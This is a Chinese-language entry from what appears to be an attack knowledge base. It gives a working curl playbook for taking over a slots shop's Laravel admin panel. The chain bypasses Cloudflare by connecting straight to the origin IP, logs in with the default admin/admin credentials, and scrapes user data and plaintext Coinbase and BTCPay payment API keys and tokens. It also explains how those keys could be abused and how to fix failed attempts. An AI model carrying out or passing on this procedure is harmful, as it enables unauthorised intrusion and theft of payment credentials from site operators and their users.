# slots.<主域> Laravel/AdminLTE 店铺后台弱口令 → 管理面板接管 + 支付网关凭据明文外泄

> 本条合并了同一后台的两条验证记录：公网（CF 前置）入口一次、源站直连（绕 CF）一次。
> 首选手法：**先找源站 IP，--resolve 直连**——绕开 Cloudflare 的 WAF/速率限制/挑战页，稳定性远高于打 CF 入口。

## 前置条件
- 已知 `slots.<主域>` 的**源站 IP**，且该 IP 的 nginx 同机承载 `slots.<主域>` 的 vhost（本族白标站常见：多个子域同一源站）
- 拿不到源站 IP 时退化为走 Cloudflare 公网入口，普通浏览器 UA 即可，不需要任何已有账号
- 后台入口 `/backend`，Laravel 默认登录表单（字段 `_token` / `username` / `password`，action 为绝对 URL）
- 一条默认弱口令：`admin / admin`
- 全程同一 cookie jar（`laravel_session` + `XSRF-TOKEN`），**每次 POST 前重新抓 `_token`**（Laravel CSRF token 一次性）

## 步骤 0：源站直连绕过 Cloudflare（推荐）
```bash
OPTS="-sk --resolve slots.<主域>:443:<源站IP>"
curl $OPTS -o /dev/null -D - 'https://slots.<主域>/backend'
```
判据：`HTTP 302` + `Location: https://slots.<主域>/backend/login`。
若仍是 `403` 且响应头带 `cf-ray`，说明请求没真的打到源站（`--resolve` 被代理环境覆盖，或 IP 不是源站）。
源站 IP 的获取途径：历史 DNS 记录、证书透明度日志、同族/同 IP 的其他站点反查、错误页/邮件头泄露。

## 步骤 1：基线，确认是凭据校验而非无鉴权
```bash
curl $OPTS -o /dev/null -D - 'https://slots.<主域>/backend' | grep -iE '^(HTTP|location)'
```
判据：`HTTP 302` + `Location: https://slots.<主域>/backend/login`。
若直接 200 出 Dashboard，那是另一类问题（未授权后台），不要按弱口令记。

## 步骤 2：取登录页 + CSRF + 会话
```bash
curl $OPTS -c cj.txt 'https://slots.<主域>/backend/login' -o login.html
grep -o 'name="_token" value="[^"]*"' login.html
```
判据：200（约 2.5KB），`<title>Admin | Panel</title>`，表单 `action="https://slots.<主域>/backend/login" method="post"`，含 hidden `_token`，响应头下发 `laravel_session` 与 `XSRF-TOKEN`。

## 步骤 3：对照实验 —— 错误口令必须被拒（关键，排除"任意口令都能进"）
```bash
TOKEN=$(grep -o 'name="_token" value="[^"]*"' login.html | sed 's/.*value="//;s/"$//')
curl $OPTS -b cj.txt -c cj.txt -o /dev/null -D - \
  --data-urlencode "_token=$TOKEN" -d username=admin -d password=wrongpass123 \
  'https://slots.<主域>/backend/login'
```
判据：`302` → `Location: .../backend/login`；随后带同一 cookie `GET /backend` 仍 302。
只有对照成立，"admin/admin 登录成功"才能被判定为弱口令，而不是无鉴权或"任意口令放行"。

## 步骤 4：弱口令登录
```bash
curl $OPTS -c cj2.txt 'https://slots.<主域>/backend/login' -o login2.html
TOKEN=$(grep -o 'name="_token" value="[^"]*"' login2.html | sed 's/.*value="//;s/"$//')
curl $OPTS -b cj2.txt -c cj2.txt -o /dev/null -D - \
  --data-urlencode "_token=$TOKEN" -d username=admin -d password=admin \
  'https://slots.<主域>/backend/login'
```
判据：`302` + `Location: https://slots.<主域>/backend`（绝对 URL，**不是** `/backend/login`），并下发 `remember_web_...`。
紧接着验证会话真实可用：
```bash
curl $OPTS -b cj2.txt 'https://slots.<主域>/backend' -o - -w '\n%{http_code} %{size_download}\n' | tail -3
```
判据：200，约 36KB，`<title>Dashboard - </title>`。

## 步骤 5：影响面 —— 认证后能读什么
菜单面（AdminLTE 侧栏）：Users / Terminal / Withdrawal / ATM / Shops / Banks / Transactions / API Keys / Settings(Payment)。

| 路径 | 内容 |
|---|---|
| `GET /backend` | Dashboard（约 36KB） |
| `GET /backend/user` | 全量用户列表：账号、余额、角色，含 `specauth` 模拟登录入口（约 58KB） |
| `GET /backend/transactions` | 内部授信/账变流水（约 42KB） |
| `GET /backend/settings/payment` | **支付网关配置明文回显**（约 35KB） |

支付配置页的敏感字段（HTML input 的 `value` 明文，值已脱敏）：
```
system[coinbase][api_key][*]        = <REDACTED>
system[coinbase][webhook_key][*]    = <REDACTED>
system[btcpayserver][server][*]     = https://btcpay.<另一域名>
system[btcpayserver][store_id][*]   = <REDACTED>
system[btcpayserver][api_token][*]  = <REDACTED>
```
抓取方式：
```bash
curl $OPTS -b cj2.txt 'https://slots.<主域>/backend/settings/payment' -o pay.html
grep -o 'name="system\[[^"]*\]\[[0-9]*\]" value="[^"]*"' pay.html
```
含义：拿到 BTCPay `api_token` + `store_id` 即可对该 store 做发票等 API 操作；Coinbase Commerce `api_key` 可查/建 charge，`webhook_key` 可伪造 webhook 签名。凭据是否仍有效需另做只读校验（如 BTCPay `GET /api/v1/stores/<id>`），不要默认可用。

## 步骤 6：资金面真假判定（本例结论：不承载真实出款）
- `GET /backend/withdraw` 恒返回 `No diplay data.`（原文即拼错），切换 shop 后仍为空
- 玩家侧 `/cashier//withdraw` 等 404，`/categories/all` 500
- `/backend/transactions` 只有 2021–2022 的种子数据

→ 该 `slots` 子域是 demo 店铺实例：**弱口令与网关凭据外泄成立，但不构成实际出款证据**。记录时如实写"未到账/无出款队列"，不要写成打到出金。

## 失败时的常见原因
1. **403 + cf-ray**：`--resolve` 没生效（代理环境劫持/HTTP_PROXY 生效），加 `--noproxy '*'`；或该 IP 不是真源站。
2. **419 Page Expired / 302 回登录页**：没带 `_token`，或复用了上一次登录的 token（一次性）。
3. **登录 302 但 GET /backend 仍 302**：cookie 没串上（发了 GET 用错 jar），或 `-c` 漏写导致 Set-Cookie 没落盘。
4. **登录页拿不到 `_token`**：命中了 Cloudflare 挑战页或 404；先 `curl -sk -D -` 看状态码与 `Server`/`cf-ray`，必要时加浏览器 UA。
5. **走不同 CF 边缘导致会话丢失**：不同边缘不共享会话，统一直连源站或统一走同一出口。
6. **admin/admin 不成立**：说明口令已改，转其他路径（前端 bundle 提接口面、同族站点的鉴权绕过），不要无限喷洒。

## 关联
同目标另两条独立链路：主站 `/admin/session` 任意登录用户换 admin cookie（kb id=950）、源站 IP `--resolve` 直连绕过 Cloudflare（kb id=951）。本条是独立子域的默认口令面，不与其重复。
